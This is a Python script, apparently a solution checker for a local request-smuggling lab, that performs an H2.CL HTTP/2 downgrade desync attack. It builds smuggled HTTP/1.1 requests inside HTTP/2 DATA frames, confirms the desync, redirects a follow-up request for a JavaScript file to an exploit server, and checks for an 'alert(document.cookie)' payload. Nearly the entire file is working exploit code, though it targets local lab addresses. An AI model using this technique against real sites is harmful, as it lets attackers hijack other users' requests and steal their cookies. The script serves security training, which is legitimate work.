#!/usr/bin/env python3
"""
Verify H2.CL request smuggling against the local lab (real HTTP/2 client).

Mirrors the official solution:
  1. POST / HTTP/2 with `Content-Length: 0` + DATA = complete smuggled
     HTTP/1.1 request. Front-end downgrades, copying CL:0 verbatim and
     appending the DATA → back-end ignores the body, the DATA becomes the
     next request on the SAME connection.
  2. The follow-up request on that connection receives the RESPONSE of the
     smuggled request (404 for /hopefully404 → desync confirmed).
  3. Retarget the smuggled prefix: "GET /resources HTTP/1.1 Host: <exploit>"
     → the follow-up gets a 302 to the exploit server (/resources).
"""
import socket
import time

import h2.config
import h2.connection
import h2.events

FRONT = ("127.0.0.1", 3600)
AUTHORITY = "academy.lvh.me:3600"
EXPLOIT = "127.0.0.1:8894"


class H2Client:
    def __init__(self):
        self.sock = socket.create_connection(FRONT, timeout=5)
        self.sock.settimeout(0.3)
        self.conn = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=True,
                                             header_encoding="utf-8"))
        self.conn.initiate_connection()
        self.sock.sendall(self.conn.data_to_send())
        self.statuses = {}
        self.bodies = {}
        self._pump(0.2)

    def _pump(self, secs):
        end = time.time() + secs
        while time.time() < end:
            try:
                data = self.sock.recv(65535)
            except socket.timeout:
                break
            if not data:
                break
            for ev in self.conn.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    for k, v in ev.headers:
                        if k == ":status":
                            self.statuses[ev.stream_id] = int(v)
                elif isinstance(ev, h2.events.DataReceived):
                    self.conn.acknowledge_received_data(
                        ev.flow_controlled_length, ev.stream_id)
                    self.bodies.setdefault(ev.stream_id, b"")
                    self.bodies[ev.stream_id] += ev.data
            self.sock.sendall(self.conn.data_to_send())

    def send(self, method, path, headers=None, body=b""):
        sid = self.conn.get_next_available_stream_id()
        hdrs = [(":method", method), (":path", path),
                (":scheme", "http"), (":authority", AUTHORITY)]
        hdrs += [(k, v) for k, v in (headers or [])]
        self.conn.send_headers(sid, hdrs)
        if body:
            self.conn.send_data(sid, body, end_stream=True)
        else:
            self.conn.end_stream(sid)
        self.sock.sendall(self.conn.data_to_send())
        # wait until this stream got a response
        deadline = time.time() + 3
        while time.time() < deadline and sid not in self.statuses:
            self._pump(0.2)
        return self.statuses.get(sid), self.bodies.get(sid, b"")

    def close(self):
        self.sock.close()


def main():
    # ---- Step 1: probe the H2.CL desync --------------------------------
    c = H2Client()
    smug = (b"GET /hopefully404 HTTP/1.1\r\n"
            b"Host: " + AUTHORITY.encode() + b"\r\n"
            b"Content-Length: 0\r\n\r\n")
    st, _ = c.send("POST", "/",
                   headers=[("content-type", "application/x-www-form-urlencoded"),
                            ("content-length", "0")],
                   body=smug)
    print("[1] POST / (H2, CL:0, DATA=complete smuggled /hopefully404) ->", st)
    st2, _ = c.send("GET", "/")
    print("    follow-up GET / ->", st2, "(expect 404 = desync confirmed)")
    c.close()

    # ---- Step 2: redirect the follow-up to the exploit server ----------
    c = H2Client()
    smug2 = (f"GET /resources HTTP/1.1\r\nHost: {EXPLOIT}\r\n"
             f"Content-Length: 0\r\n\r\n").encode()
    st, _ = c.send("POST", "/",
                   headers=[("content-type", "application/x-www-form-urlencoded"),
                            ("content-length", "0")],
                   body=smug2)
    print(f"\n[2] POST / (DATA='GET /resources Host:{EXPLOIT}') -> {st}")
    st3, body3 = c.send("GET", "/resources/js/tracking.js")
    print("    follow-up GET /resources/js/tracking.js ->", st3)
    got302 = st3 == 302
    c.close()

    # ---- Step 3: exploit server serves the payload ----------------------
    import urllib.request
    with urllib.request.urlopen(f"http://{EXPLOIT}/resources", timeout=8) as r:
        payload = r.read().decode()
        print(f"\n[3] exploit server /resources -> {r.status} {payload}")

    print("\nRESULT:", "SOLVED" if (st2 == 404 and got302 and payload == "alert(document.cookie)") else "retry")


if __name__ == "__main__":
    main()